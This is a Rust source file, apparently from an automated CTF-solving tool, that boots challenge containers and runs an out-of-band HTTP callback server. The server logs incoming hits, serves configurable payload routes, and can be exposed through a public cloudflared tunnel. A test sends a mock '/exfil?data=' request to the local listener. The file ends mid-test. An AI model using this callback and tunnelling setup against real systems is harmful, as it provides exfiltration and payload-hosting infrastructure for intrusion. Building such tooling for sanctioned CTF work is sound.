use std::collections::{BTreeMap, HashSet, VecDeque};
use std::path::{Path, PathBuf};
use std::process::Stdio;
use std::sync::{Arc, Mutex as StdMutex};
use std::time::Duration;

use ctf_core::sanitize::scrub_sensitive_text;
use ctf_solver::verifier::{
    CanaryComposeSession, ComposeCliRunner, VerifierGate, find_dockerfile,
    parse_compose_service_ports, parse_compose_services_and_primary_port,
};
use regex::Regex;
use serde::Serialize;
use serde_json::json;
use tokio::io::{AsyncBufReadExt, AsyncReadExt, AsyncWriteExt, BufReader};
use tokio::net::{TcpListener, TcpStream};
use tokio::process::{Child, Command};
use tokio::task::JoinHandle;
use tokio_util::sync::CancellationToken;

use super::status::lock_unpoisoned;

const MAX_OOB_HEADER_BYTES: usize = 8 * 1024;
const MAX_OOB_BODY_BYTES: usize = 64 * 1024;
const MAX_OOB_TOTAL_ROUTE_BYTES: usize = 256 * 1024;
const MAX_OOB_ROUTES: usize = 32;
const MAX_OOB_CALLBACK_HITS: usize = 128;
const MAX_OOB_HIT_BODY_BYTES: usize = 8 * 1024;
const MAX_OOB_HIT_CHARS: usize = 256;
const MAX_OOB_PROBE_NONCES: usize = 16;
const OOB_CONN_IO_TIMEOUT_MS: u64 = 1_500;
const OOB_TEARDOWN_WAIT_MS: u64 = 500;
const LOCAL_COMPOSE_DISCOVERY_TIMEOUT_SECS: u64 = 5;
const LOCAL_COMPOSE_BOOT_TIMEOUT_SECS: u64 = 120;
const LOCAL_COMPOSE_TEARDOWN_TIMEOUT_SECS: u64 = 35;
const PUBLIC_TUNNEL_URL_TIMEOUT_SECS: u64 = 15;
const PUBLIC_TUNNEL_PROBE_ATTEMPTS: usize = 6;
const PUBLIC_TUNNEL_PROBE_INTERVAL_MS: u64 = 1_500;
const PUBLIC_TUNNEL_PROBE_REQ_TIMEOUT_SECS: u64 = 4;

#[derive(Debug, Clone, Default)]
pub(super) struct LocalEnvStartOptions {
    pub(super) enable_compose: bool,
    pub(super) enable_oob_callback: bool,
    pub(super) public_callback_url: Option<String>,
    pub(super) enable_public_tunnel: bool,
    pub(super) remote_target_is_non_loopback: bool,
}

#[derive(Debug, Clone)]
struct CallbackRoute {
    status: u16,
    content_type: String,
    body: Vec<u8>,
}

#[derive(Debug, Clone, Serialize)]
struct CallbackHitRecord {
    seq: u64,
    method: String,
    path: String,
    query: String,
    body: String,
}

#[derive(Debug, Default)]
struct CallbackHubState {
    routes: BTreeMap<String, CallbackRoute>,
    total_route_bytes: usize,
    hits: VecDeque<CallbackHitRecord>,
    next_seq: u64,
    probe_nonces: HashSet<String>,
    summaries: Vec<String>,
}

struct ParsedHttpRequest {
    method: String,
    raw_target: String,
    path: String,
    query: String,
    headers: BTreeMap<String, String>,
    body: Vec<u8>,
}

struct PublicTunnelHandle {
    public_url: String,
    child: Child,
    stderr_drain: JoinHandle<()>,
}

fn generate_hex_token_16() -> String {
    let bytes: [u8; 16] = rand::random();
    let mut out = String::with_capacity(32);
    for b in bytes {
        use std::fmt::Write;
        let _ = write!(&mut out, "{b:02x}");
    }
    out
}

fn constant_time_eq(a: &[u8], b: &[u8]) -> bool {
    if a.len() != b.len() {
        return false;
    }
    let mut diff: u8 = 0;
    for (x, y) in a.iter().zip(b.iter()) {
        diff |= x ^ y;
    }
    diff == 0
}

fn sanitize_header_value(raw: &str, fallback: &str) -> String {
    let cleaned: String = raw
        .chars()
        .filter(|ch| !matches!(ch, '\r' | '\n' | '\0') && !ch.is_control())
        .take(160)
        .collect();
    let trimmed = cleaned.trim();
    if trimmed.is_empty() {
        fallback.to_owned()
    } else {
        trimmed.to_owned()
    }
}

fn format_scrubbed_summary(method: &str, raw_target: &str) -> Option<String> {
    let raw_summary = format!("{method} {raw_target}");
    let scrubbed = scrub_sensitive_text(&raw_summary, None, None);
    let cleaned: String = scrubbed
        .chars()
        .map(|ch| if ch.is_control() { ' ' } else { ch })
        .collect();
    let compact = cleaned.split_whitespace().collect::<Vec<_>>().join(" ");
    if compact.is_empty() {
        return None;
    }
    Some(compact.chars().take(MAX_OOB_HIT_CHARS).collect())
}

fn http_status_reason(status: u16) -> &'static str {
    match status {
        200 => "OK",
        201 => "Created",
        204 => "No Content",
        301 => "Moved Permanently",
        302 => "Found",
        307 => "Temporary Redirect",
        400 => "Bad Request",
        403 => "Forbidden",
        404 => "Not Found",
        413 => "Payload Too Large",
        _ => "OK",
    }
}

fn find_header_terminator(buf: &[u8]) -> Option<usize> {
    buf.windows(4).position(|w| w == b"\r\n\r\n")
}

async fn read_http_request(stream: &mut TcpStream) -> Option<ParsedHttpRequest> {
    let mut raw: Vec<u8> = Vec::with_capacity(4_096);
    let mut chunk = [0u8; 4_096];
    let mut header_end: Option<usize> = None;

    while header_end.is_none() && raw.len() < MAX_OOB_HEADER_BYTES {
        let n = tokio::time::timeout(
            Duration::from_millis(OOB_CONN_IO_TIMEOUT_MS),
            stream.read(&mut chunk),
        )
        .await
        .ok()
        .and_then(Result::ok)
        .unwrap_or(0);
        if n == 0 {
            break;
        }
        if let Some(slice) = chunk.get(..n) {
            raw.extend_from_slice(slice);
        }
        header_end = find_header_terminator(&raw);
    }

    let header_bytes_len = header_end.unwrap_or(raw.len());
    let header_slice = raw.get(..header_bytes_len)?;
    let header_text = String::from_utf8_lossy(header_slice);
    let mut lines = header_text.split("\r\n");
    let first_line = lines.next()?.trim();
    if first_line.is_empty() {
        return None;
    }
    let mut parts = first_line.split_whitespace();
    let method = parts.next()?.trim().to_ascii_uppercase();
    let raw_target = parts.next().unwrap_or("/").trim().to_owned();
    let (path, query) = match raw_target.split_once('?') {
        Some((p, q)) => (p.to_owned(), q.to_owned()),
        None => (raw_target.clone(), String::new()),
    };

    let mut headers: BTreeMap<String, String> = BTreeMap::new();
    for line in lines {
        if let Some((k, v)) = line.split_once(':') {
            let key = k.trim().to_ascii_lowercase();
            let val = v.trim().to_owned();
            if !key.is_empty() {
                headers.insert(key, val);
            }
        }
    }

    let content_length = headers
        .get("content-length")
        .and_then(|v| v.parse::<usize>().ok())
        .unwrap_or(0)
        .min(MAX_OOB_BODY_BYTES);

    let body_start = header_end.map_or(raw.len(), |idx| idx.saturating_add(4));
    let mut body: Vec<u8> = raw
        .get(body_start..)
        .map(|s| s.iter().copied().take(MAX_OOB_BODY_BYTES).collect())
        .unwrap_or_default();

    while body.len() < content_length {
        let remaining = content_length.saturating_sub(body.len());
        let to_read = remaining.min(chunk.len());
        let Some(dst) = chunk.get_mut(..to_read) else {
            break;
        };
        let n = tokio::time::timeout(
            Duration::from_millis(OOB_CONN_IO_TIMEOUT_MS),
            stream.read(dst),
        )
        .await
        .ok()
        .and_then(Result::ok)
        .unwrap_or(0);
        if n == 0 {
            break;
        }
        if let Some(slice) = chunk.get(..n) {
            body.extend_from_slice(slice);
        }
    }
    body.truncate(content_length.max(body.len().min(MAX_OOB_BODY_BYTES)));

    Some(ParsedHttpRequest {
        method,
        raw_target,
        path,
        query,
        headers,
        body,
    })
}

fn build_http_response(
    status: u16,
    content_type: &str,
    extra_headers: &[(&str, &str)],
    body: &[u8],
) -> Vec<u8> {
    let reason = http_status_reason(status);
    let mut head = format!(
        "HTTP/1.1 {status} {reason}\r\nContent-Type: {content_type}\r\nAccess-Control-Allow-Origin: *\r\nCache-Control: no-store\r\n"
    );
    for (k, v) in extra_headers {
        head.push_str(k);
        head.push_str(": ");
        head.push_str(v);
        head.push_str("\r\n");
    }
    head.push_str(&format!(
        "Content-Length: {}\r\nConnection: close\r\n\r\n",
        body.len()
    ));
    let mut out = Vec::with_capacity(head.len().saturating_add(body.len()));
    out.extend_from_slice(head.as_bytes());
    out.extend_from_slice(body);
    out
}

fn build_json_response(status: u16, value: &serde_json::Value) -> Vec<u8> {
    let body = serde_json::to_vec(value).unwrap_or_else(|_| b"{}".to_vec());
    build_http_response(status, "application/json; charset=utf-8", &[], &body)
}

fn has_proxy_forwarding_headers(headers: &BTreeMap<String, String>) -> bool {
    headers.contains_key("x-forwarded-for")
        || headers.contains_key("forwarded")
        || headers.contains_key("cf-connecting-ip")
        || headers.contains_key("true-client-ip")
        || headers.contains_key("x-real-ip")
}

fn parse_query_param<'a>(query: &'a str, key: &str) -> Option<&'a str> {
    for pair in query.split('&') {
        if let Some((k, v)) = pair.split_once('=')
            && k == key
        {
            return Some(v);
        }
    }
    None
}

fn handle_control_plane_request(
    req: &ParsedHttpRequest,
    state: &Arc<StdMutex<CallbackHubState>>,
    control_token: &str,
) -> Vec<u8> {
    if has_proxy_forwarding_headers(&req.headers) {
        return build_json_response(
            403,
            &json!({ "ok": false, "error": "control plane rejects proxied requests" }),
        );
    }
    let supplied = req
        .headers
        .get("x-ctf-token")
        .map(String::as_str)
        .unwrap_or_default();
    if !constant_time_eq(supplied.as_bytes(), control_token.as_bytes()) {
        return build_json_response(
            403,
            &json!({ "ok": false, "error": "invalid control token" }),
        );
    }

    if (req.method == "POST" || req.method == "PUT") && req.path.starts_with("/_ctf/routes/") {
        let suffix = req.path.trim_start_matches("/_ctf/routes/");
        let clean_suffix = suffix.trim_start_matches('/');
        if clean_suffix.is_empty() || clean_suffix.starts_with("_ctf") {
            return build_json_response(400, &json!({ "ok": false, "error": "invalid route path" }));
        }
        let route_key = format!("/{clean_suffix}");
        let content_type = req
            .headers
            .get("x-ctf-content-type")
            .map(|v| sanitize_header_value(v, "text/html; charset=utf-8"))
            .unwrap_or_else(|| String::from("text/html; charset=utf-8"));
        let status = req
            .headers
            .get("x-ctf-status")
            .and_then(|v| v.parse::<u16>().ok())
            .map_or(200, |s| s.clamp(100, 599));

        let mut guard = lock_unpoisoned(state);
        let existing_len = guard.routes.get(&route_key).map_or(0, |r| r.body.len());
        let is_new_route = !guard.routes.contains_key(&route_key);
        if is_new_route && guard.routes.len() >= MAX_OOB_ROUTES {
            return build_json_response(
                413,
                &json!({ "ok": false, "error": "route capacity exceeded" }),
            );
        }
        let new_total = guard
            .total_route_bytes
            .saturating_sub(existing_len)
            .saturating_add(req.body.len());
        if new_total > MAX_OOB_TOTAL_ROUTE_BYTES {
            return build_json_response(
                413,
                &json!({ "ok": false, "error": "total route payload bytes exceeded" }),
            );
        }
        guard.total_route_bytes = new_total;
        let bytes_len = req.body.len();
        guard.routes.insert(
            route_key.clone(),
            CallbackRoute {
                status,
                content_type,
                body: req.body.clone(),
            },
        );
        return build_json_response(
            200,
            &json!({ "ok": true, "path": route_key, "bytes": bytes_len, "status": status }),
        );
    }

    if req.method == "GET" && req.path == "/_ctf/hits" {
        let since = parse_query_param(&req.query, "since")
            .and_then(|v| v.parse::<u64>().ok())
            .unwrap_or(0);
        let guard = lock_unpoisoned(state);
        let hits: Vec<CallbackHitRecord> = guard
            .hits
            .iter()
            .filter(|h| h.seq > since)
            .cloned()
            .collect();
        return build_json_response(200, &json!({ "ok": true, "hits": hits }));
    }

    if req.method == "POST" && req.path == "/_ctf/reset" {
        let clear_all = parse_query_param(&req.query, "all") == Some("1");
        let mut guard = lock_unpoisoned(state);
        guard.hits.clear();
        guard.summaries.clear();
        if clear_all {
            guard.routes.clear();
            guard.total_route_bytes = 0;
        }
        return build_json_response(200, &json!({ "ok": true }));
    }

    build_json_response(404, &json!({ "ok": false, "error": "unknown control endpoint" }))
}

fn handle_callback_request(
    req: &ParsedHttpRequest,
    state: &Arc<StdMutex<CallbackHubState>>,
    control_token: &str,
) -> Vec<u8> {
    if let Some(nonce) = req.path.strip_prefix("/_ctf_probe_") {
        let trimmed = nonce.trim();
        if !trimmed.is_empty() && trimmed.len() <= 64 {
            let mut guard = lock_unpoisoned(state);
            if guard.probe_nonces.len() >= MAX_OOB_PROBE_NONCES {
                guard.probe_nonces.clear();
            }
            guard.probe_nonces.insert(trimmed.to_owned());
        }
        return build_http_response(200, "text/plain; charset=utf-8", &[], b"PROBE_OK");
    }

    if req.path == "/_ctf" || req.path.starts_with("/_ctf/") {
        return handle_control_plane_request(req, state, control_token);
    }

    if req.method == "OPTIONS" {
        return build_http_response(
            204,
            "text/plain; charset=utf-8",
            &[
                ("Access-Control-Allow-Methods", "GET, POST, PUT, OPTIONS"),
                ("Access-Control-Allow-Headers", "*"),
                ("Access-Control-Max-Age", "600"),
            ],
            b"",
        );
    }

    let body_text = String::from_utf8_lossy(
        req.body
            .get(..req.body.len().min(MAX_OOB_HIT_BODY_BYTES))
            .unwrap_or(&req.body),
    )
    .into_owned();
    let summary_opt = format_scrubbed_summary(&req.method, &req.raw_target);

    let route_opt = {
        let mut guard = lock_unpoisoned(state);
        guard.next_seq = guard.next_seq.saturating_add(1);
        let seq = guard.next_seq;
        if guard.hits.len() >= MAX_OOB_CALLBACK_HITS {
            let _ = guard.hits.pop_front();
        }
        guard.hits.push_back(CallbackHitRecord {
            seq,
            method: req.method.clone(),
            path: req.path.clone(),
            query: req.query.clone(),
            body: body_text,
        });
        if let Some(summary) = summary_opt
            && guard.summaries.len() < MAX_OOB_CALLBACK_HITS
        {
            guard.summaries.push(summary);
        }
        guard.routes.get(&req.path).cloned()
    };

    if let Some(route) = route_opt {
        build_http_response(route.status, &route.content_type, &[], &route.body)
    } else {
        build_http_response(200, "text/plain; charset=utf-8", &[], b"OK")
    }
}

fn spawn_oob_callback_server(
    listener: TcpListener,
    hub_state: Arc<StdMutex<CallbackHubState>>,
    control_token: String,
    cancel: CancellationToken,
) -> JoinHandle<()> {
    tokio::spawn(async move {
        loop {
            tokio::select! {
                biased;
                _ = cancel.cancelled() => break,
                accepted = listener.accept() => {
                    let Ok((mut stream, _peer)) = accepted else {
                        continue;
                    };
                    let state_arc = Arc::clone(&hub_state);
                    let token_owned = control_token.clone();
                    tokio::spawn(async move {
                        let resp = match read_http_request(&mut stream).await {
                            Some(req) => handle_callback_request(&req, &state_arc, &token_owned),
                            None => build_http_response(200, "text/plain; charset=utf-8", &[], b"OK"),
                        };
                        let _ = tokio::time::timeout(
                            Duration::from_millis(OOB_CONN_IO_TIMEOUT_MS),
                            stream.write_all(&resp),
                        )
                        .await;
                        let _ = stream.shutdown().await;
                    });
                }
            }
        }
    })
}

fn resolve_cloudflared_binary() -> Option<PathBuf> {
    if let Ok(path_env) = std::env::var("PATH") {
        for dir in std::env::split_paths(&path_env) {
            let cand = dir.join("cloudflared");
            if cand.is_file() {
                return Some(cand);
            }
        }
    }
    if let Ok(home) = std::env::var("HOME") {
        let local_bin = PathBuf::from(home).join(".local/bin/cloudflared");
        if local_bin.is_file() {
            return Some(local_bin);
        }
    }
    None
}

fn extract_trycloudflare_url(line: &str) -> Option<String> {
    let re = Regex::new(r"https://[A-Za-z0-9-]+\.trycloudflare\.com").ok()?;
    re.find(line).map(|m| m.as_str().to_owned())
}

fn terminate_tunnel_child(child: &mut Child) {
    #[cfg(unix)]
    {
        if let Some(pid_u32) = child.id()
            && let Ok(pid_i32) = i32::try_from(pid_u32)
            && pid_i32 > 1
        {
            let _ = ctf_solver::sandbox::WorkerSandbox::kill_process_group_now(pid_i32);
        }
    }
    let _ = child.start_kill();
}

async fn probe_public_tunnel_url(
    public_url: &str,
    hub_state: &Arc<StdMutex<CallbackHubState>>,
) -> bool {
    let nonce = generate_hex_token_16();
    let probe_url = format!("{}/_ctf_probe_{nonce}", public_url.trim_end_matches('/'));
    for attempt in 0..PUBLIC_TUNNEL_PROBE_ATTEMPTS {
        let probe_ok = tokio::time::timeout(
            Duration::from_secs(PUBLIC_TUNNEL_PROBE_REQ_TIMEOUT_SECS.saturating_add(1)),
            async {
                let mut cmd = Command::new("curl");
                cmd.args([
                    "-fsS",
                    "--max-time",
                    &PUBLIC_TUNNEL_PROBE_REQ_TIMEOUT_SECS.to_string(),
                    &probe_url,
                ])
                .stdin(Stdio::null())
                .stdout(Stdio::null())
                .stderr(Stdio::null());
                cmd.status().await.ok().is_some_and(|st| st.success())
            },
        )
        .await
        .ok()
        .unwrap_or(false);

        let seen = {
            let guard = lock_unpoisoned(hub_state);
            guard.probe_nonces.contains(&nonce)
        };
        if probe_ok && seen {
            return true;
        }
        if attempt + 1 < PUBLIC_TUNNEL_PROBE_ATTEMPTS {
            tokio::time::sleep(Duration::from_millis(PUBLIC_TUNNEL_PROBE_INTERVAL_MS)).await;
        }
    }
    false
}

async fn start_cloudflared_quick_tunnel(
    local_port: u16,
    hub_state: &Arc<StdMutex<CallbackHubState>>,
) -> Option<PublicTunnelHandle> {
    let bin = resolve_cloudflared_binary()?;
    let mut cmd = Command::new(bin);
    cmd.args([
        "tunnel",
        "--url",
        &format!("http://127.0.0.1:{local_port}"),
        "--no-autoupdate",
    ])
    .stdin(Stdio::null())
    .stdout(Stdio::null())
    .stderr(Stdio::piped())
    .kill_on_drop(true);
    #[cfg(unix)]
    {
        cmd.process_group(0);
    }

    let mut child = cmd.spawn().ok()?;
    let stderr = child.stderr.take()?;
    let mut reader = BufReader::new(stderr);
    let mut line = String::new();

    let found_url = tokio::time::timeout(
        Duration::from_secs(PUBLIC_TUNNEL_URL_TIMEOUT_SECS),
        async {
            loop {
                line.clear();
                match reader.read_line(&mut line).await {
                    Ok(0) | Err(_) => return None,
                    Ok(_) => {
                        if let Some(url) = extract_trycloudflare_url(&line) {
                            return Some(url);
                        }
                    }
                }
            }
        },
    )
    .await
    .ok()
    .flatten();

    let Some(public_url) = found_url else {
        terminate_tunnel_child(&mut child);
        return None;
    };

    let stderr_drain = tokio::spawn(async move {
        let mut sink = tokio::io::sink();
        let _ = tokio::io::copy(&mut reader, &mut sink).await;
    });

    if !probe_public_tunnel_url(&public_url, hub_state).await {
        stderr_drain.abort();
        terminate_tunnel_child(&mut child);
        return None;
    }

    Some(PublicTunnelHandle {
        public_url,
        child,
        stderr_drain,
    })
}

async fn start_compose_session_for_challenge(challenge_dir: &Path) -> Option<CanaryComposeSession> {
    let dir_owned = challenge_dir.to_path_buf();
    let (compose_file, dockerfile) = tokio::time::timeout(
        Duration::from_secs(LOCAL_COMPOSE_DISCOVERY_TIMEOUT_SECS),
        tokio::task::spawn_blocking(move || {
            let compose = VerifierGate::find_compose_file(&dir_owned);
            let df = if compose.is_none() {
                find_dockerfile(&dir_owned)
            } else {
                None
            };
            (compose, df)
        }),
    )
    .await
    .ok()
    .and_then(Result::ok)?;

    if compose_file.is_none() && dockerfile.is_none() {
        return None;
    }

    let detector = ComposeCliRunner::default();
    let engine = detector.detect_engine_async().await?;
    let runner = ComposeCliRunner {
        preferred_engine: Some(engine),
    };

    let boot_res = tokio::time::timeout(Duration::from_secs(LOCAL_COMPOSE_BOOT_TIMEOUT_SECS), async {
        if let Some(compose_path) = compose_file {
            let raw = tokio::fs::read_to_string(&compose_path)
                .await
                .unwrap_or_default();
            let (all_services, primary_service, primary_port) = if raw.is_empty() {
                (vec![String::from("app")], String::from("app"), 8000)
            } else {
                parse_compose_services_and_primary_port(&raw)
            };
            let parsed_ports = parse_compose_service_ports(&raw);
            let mut container_ports: Vec<(String, u16)> = Vec::new();
            for sp in parsed_ports {
                let pair = (sp.service, sp.container_port);
                if !container_ports.contains(&pair) {
                    container_ports.push(pair);
                }
            }
            if container_ports.is_empty() {
                container_ports.push((primary_service, primary_port));
            }
            runner
                .start_canary_harness(&compose_path, &all_services, &container_ports)
                .await
        } else if let Some(df_path) = dockerfile {
            runner.start_dockerfile_canary_harness(&df_path).await
        } else {
            Err(ctf_core::error::CtfError::verifier(
                "no compose file or Dockerfile candidate",
            ))
        }
    })
    .await;

    let Ok(Ok(mut session)) = boot_res else {
        return None;
    };

    if session.primary_port().is_none() {
        let _ = ComposeCliRunner::teardown(&mut session).await;
        return None;
    }

    Some(session)
}

struct OobStartupGuard {
    cancel: Option<CancellationToken>,
    handle: Option<JoinHandle<()>>,
}

impl OobStartupGuard {
    fn new(cancel: CancellationToken, handle: JoinHandle<()>) -> Self {
        Self {
            cancel: Some(cancel),
            handle: Some(handle),
        }
    }

    fn disarm(&mut self) -> Option<JoinHandle<()>> {
        self.cancel = None;
        self.handle.take()
    }
}

impl Drop for OobStartupGuard {
    fn drop(&mut self) {
        if let Some(cancel) = self.cancel.take() {
            cancel.cancel();
        }
        if let Some(handle) = self.handle.take() {
            handle.abort();
        }
    }
}

pub(super) struct LocalEnvLease {
    compose_session: Arc<StdMutex<Option<CanaryComposeSession>>>,
    oob_handle: StdMutex<Option<JoinHandle<()>>>,
    tunnel_handle: StdMutex<Option<PublicTunnelHandle>>,
    target_env: BTreeMap<String, String>,
    local_target_url: Option<String>,
    has_local_canary: bool,
    callback_url: Option<String>,
    public_callback_url: Option<String>,
    callback_control_url: Option<String>,
    callback_control_token: Option<String>,
    callback_reachability: Option<String>,
    callback_port: Option<u16>,
    protected_compose_project: Option<String>,
    hub_state: Arc<StdMutex<CallbackHubState>>,
    oob_cancel: CancellationToken,
}

impl LocalEnvLease {
    pub(super) async fn start_for_challenge(
        challenge_dir: &Path,
        opts: LocalEnvStartOptions,
    ) -> Option<Self> {
        let configured_public_url = opts
            .public_callback_url
            .as_deref()
            .map(|s| s.trim().trim_end_matches('/'))
            .filter(|s| s.starts_with("http://") || s.starts_with("https://"))
            .map(str::to_owned);

        if !opts.enable_compose && !opts.enable_oob_callback && configured_public_url.is_none() {
            return None;
        }

        let mut target_env: BTreeMap<String, String> = BTreeMap::new();
        let mut local_target_url: Option<String> = None;
        let mut has_local_canary = false;
        let mut callback_url: Option<String> = None;
        let mut public_callback_url: Option<String> = None;
        let mut callback_control_url: Option<String> = None;
        let mut callback_control_token: Option<String> = None;
        let mut callback_reachability: Option<String> = None;
        let mut callback_port: Option<u16> = None;
        let mut protected_compose_project: Option<String> = None;
        let hub_state: Arc<StdMutex<CallbackHubState>> =
            Arc::new(StdMutex::new(CallbackHubState::default()));
        let oob_cancel = CancellationToken::new();
        let mut oob_guard: Option<OobStartupGuard> = None;
        let mut tunnel_handle: Option<PublicTunnelHandle> = None;

        if opts.enable_oob_callback
            && let Ok(listener) = TcpListener::bind("127.0.0.1:0").await
            && let Ok(addr) = listener.local_addr()
        {
            let port = addr.port();
            let local_url = format!("http://127.0.0.1:{port}");
            let control_url = format!("{local_url}/_ctf");
            let control_token = generate_hex_token_16();
            target_env.insert(String::from("CTF_CALLBACK_PORT"), port.to_string());
            target_env.insert(String::from("CTF_LOCAL_CALLBACK_URL"), local_url.clone());
            target_env.insert(String::from("CTF_CALLBACK_URL"), local_url.clone());
            target_env.insert(
                String::from("CTF_CALLBACK_CONTROL_URL"),
                control_url.clone(),
            );
            target_env.insert(
                String::from("CTF_CALLBACK_CONTROL_TOKEN"),
                control_token.clone(),
            );
            callback_port = Some(port);
            callback_url = Some(local_url);
            callback_control_url = Some(control_url);
            callback_control_token = Some(control_token.clone());
            let handle = spawn_oob_callback_server(
                listener,
                Arc::clone(&hub_state),
                control_token,
                oob_cancel.clone(),
            );
            oob_guard = Some(OobStartupGuard::new(oob_cancel.clone(), handle));
        }

        if let Some(pub_url) = configured_public_url {
            target_env.insert(String::from("CTF_PUBLIC_CALLBACK_URL"), pub_url.clone());
            target_env.insert(String::from("CTF_CALLBACK_URL"), pub_url.clone());
            target_env.insert(
                String::from("CTF_CALLBACK_REACHABILITY"),
                String::from("public_configured"),
            );
            public_callback_url = Some(pub_url);
            callback_reachability = Some(String::from("public_configured"));
        } else if opts.enable_public_tunnel
            && opts.remote_target_is_non_loopback
            && let Some(port) = callback_port
            && let Some(handle) = start_cloudflared_quick_tunnel(port, &hub_state).await
        {
            let pub_url = handle.public_url.clone();
            target_env.insert(String::from("CTF_PUBLIC_CALLBACK_URL"), pub_url.clone());
            target_env.insert(String::from("CTF_CALLBACK_URL"), pub_url.clone());
            target_env.insert(
                String::from("CTF_CALLBACK_REACHABILITY"),
                String::from("public_tunnel"),
            );
            public_callback_url = Some(pub_url);
            callback_reachability = Some(String::from("public_tunnel"));
            tunnel_handle = Some(handle);
        }

        let compose_session_opt = if opts.enable_compose {
            start_compose_session_for_challenge(challenge_dir).await
        } else {
            None
        };

        if let Some(ref session) = compose_session_opt {
            for (k, v) in session.target_env_map() {
                target_env.insert(k, v);
            }
            if let Some(port) = session.primary_port() {
                let url = format!("http://127.0.0.1:{port}");
                target_env.insert(String::from("LOCAL_TARGET_URL"), url.clone());
                target_env.insert(String::from("LOCAL_HOST"), String::from("127.0.0.1"));
                target_env.insert(String::from("LOCAL_PORT"), port.to_string());
                local_target_url = Some(url);
            }
            if !session.canary_flag().trim().is_empty() {
                target_env.insert(
                    String::from("LOCAL_CANARY_FLAG"),
                    session.canary_flag().to_owned(),
                );
                has_local_canary = true;
            }
            protected_compose_project = Some(session.project_name().to_owned());
        }

        if compose_session_opt.is_none()
            && callback_port.is_none()
            && public_callback_url.is_none()
        {
            oob_cancel.cancel();
            return None;
        }

        let oob_handle = oob_guard.as_mut().and_then(OobStartupGuard::disarm);

        Some(Self {
            compose_session: Arc::new(StdMutex::new(compose_session_opt)),
            oob_handle: StdMutex::new(oob_handle),
            tunnel_handle: StdMutex::new(tunnel_handle),
            target_env,
            local_target_url,
            has_local_canary,
            callback_url,
            public_callback_url,
            callback_control_url,
            callback_control_token,
            callback_reachability,
            callback_port,
            protected_compose_project,
            hub_state,
            oob_cancel,
        })
    }

    pub(super) fn target_env(&self) -> BTreeMap<String, String> {
        self.target_env.clone()
    }

    pub(super) fn local_target_url(&self) -> Option<&str> {
        self.local_target_url.as_deref()
    }

    pub(super) fn has_local_canary(&self) -> bool {
        self.has_local_canary
    }

    pub(super) fn callback_url(&self) -> Option<&str> {
        self.callback_url.as_deref()
    }

    pub(super) fn public_callback_url(&self) -> Option<&str> {
        self.public_callback_url.as_deref()
    }

    pub(super) fn callback_control_url(&self) -> Option<&str> {
        self.callback_control_url.as_deref()
    }

    pub(super) fn callback_control_token(&self) -> Option<&str> {
        self.callback_control_token.as_deref()
    }

    pub(super) fn callback_reachability(&self) -> Option<&str> {
        self.callback_reachability.as_deref()
    }

    pub(super) fn callback_port(&self) -> Option<u16> {
        self.callback_port
    }

    pub(super) fn protected_compose_project(&self) -> Option<&str> {
        self.protected_compose_project.as_deref()
    }

    pub(super) fn received_callback_hits(&self) -> Vec<String> {
        lock_unpoisoned(&self.hub_state).summaries.clone()
    }

    pub(super) async fn teardown(&self) {
        self.oob_cancel.cancel();
        let tunnel_opt = lock_unpoisoned(&self.tunnel_handle).take();
        if let Some(mut handle) = tunnel_opt {
            handle.stderr_drain.abort();
            terminate_tunnel_child(&mut handle.child);
            let _ = tokio::time::timeout(Duration::from_millis(800), handle.child.wait()).await;
        }
        let handle_opt = lock_unpoisoned(&self.oob_handle).take();
        if let Some(mut handle) = handle_opt {
            let _ = tokio::time::timeout(
                Duration::from_millis(OOB_TEARDOWN_WAIT_MS),
                &mut handle,
            )
            .await;
            handle.abort();
        }
        let session_opt = lock_unpoisoned(&self.compose_session).take();
        if let Some(mut session) = session_opt {
            let teardown_res = tokio::time::timeout(
                Duration::from_secs(LOCAL_COMPOSE_TEARDOWN_TIMEOUT_SECS),
                ComposeCliRunner::teardown(&mut session),
            )
            .await;
            if teardown_res.is_err() {
                let _ = tokio::task::spawn_blocking(move || drop(session)).await;
            }
        }
    }
}

impl Drop for LocalEnvLease {
    fn drop(&mut self) {
        self.oob_cancel.cancel();
        if let Some(mut handle) = lock_unpoisoned(&self.tunnel_handle).take() {
            handle.stderr_drain.abort();
            terminate_tunnel_child(&mut handle.child);
        }
        if let Some(handle) = lock_unpoisoned(&self.oob_handle).take() {
            handle.abort();
        }
        let _ = lock_unpoisoned(&self.compose_session).take();
    }
}

#[cfg(test)]
mod tests {
    use ctf_core::error::{CtfError, CtfResult};
    use tempfile::tempdir;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::TcpStream;

    use super::*;

    async fn send_raw_http(port: u16, req: &[u8]) -> CtfResult<String> {
        let mut stream = TcpStream::connect(("127.0.0.1", port))
            .await
            .map_err(|e| CtfError::io("connect oob", e))?;
        stream
            .write_all(req)
            .await
            .map_err(|e| CtfError::io("write oob", e))?;
        let mut resp = Vec::new();
        let _ = stream.read_to_end(&mut resp).await;
        Ok(String::from_utf8_lossy(&resp).into_owned())
    }

    #[tokio::test]
    async fn start_for_challenge_returns_none_when_disabled() -> CtfResult<()> {
        let dir = tempdir().map_err(|e| CtfError::io("tempdir", e))?;
        let lease = LocalEnvLease::start_for_challenge(
            dir.path(),
            LocalEnvStartOptions::default(),
        )
        .await;
        assert!(lease.is_none());
        Ok(())
    }

    #[tokio::test]
    async fn oob_callback_server_logs_hits_and_tears_down_cleanly() -> CtfResult<()> {
        let dir = tempdir().map_err(|e| CtfError::io("tempdir", e))?;
        let lease = LocalEnvLease::start_for_challenge(
            dir.path(),
            LocalEnvStartOptions {
                enable_oob_callback: true,
                ..LocalEnvStartOptions::default()
            },
        )
        .await
        .ok_or_else(|| CtfError::internal("expected OOB callback lease"))?;

        let port = lease
            .callback_port()
            .ok_or_else(|| CtfError::internal("expected callback port"))?;
        let expected_url = format!("http://127.0.0.1:{port}");
        let expected_port = port.to_string();
        assert_eq!(lease.callback_url(), Some(expected_url.as_str()));
        assert!(lease.local_target_url().is_none());
        assert!(!lease.has_local_canary());
        assert!(lease.protected_compose_project().is_none());
        assert!(lease.callback_control_url().is_some());
        assert!(lease.callback_control_token().is_some());

        let env = lease.target_env();
        assert_eq!(
            env.get("CTF_CALLBACK_PORT").map(String::as_str),
            Some(expected_port.as_str())
        );
        assert_eq!(
            env.get("CTF_CALLBACK_URL").map(String::as_str),
            Some(expected_url.as_str())
        );

        let resp_text = send_raw_http(
            port,
            b"GET /exfil?data=hello123 HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n",
        )
        .await?;
        assert!(resp_text.contains("200 OK"));
        assert!(resp_text.ends_with("\r\n\r\nOK"));

        let mut hits = Vec::new();
        for _ in 0..20 {
            hits = lease.received_callback_hits();
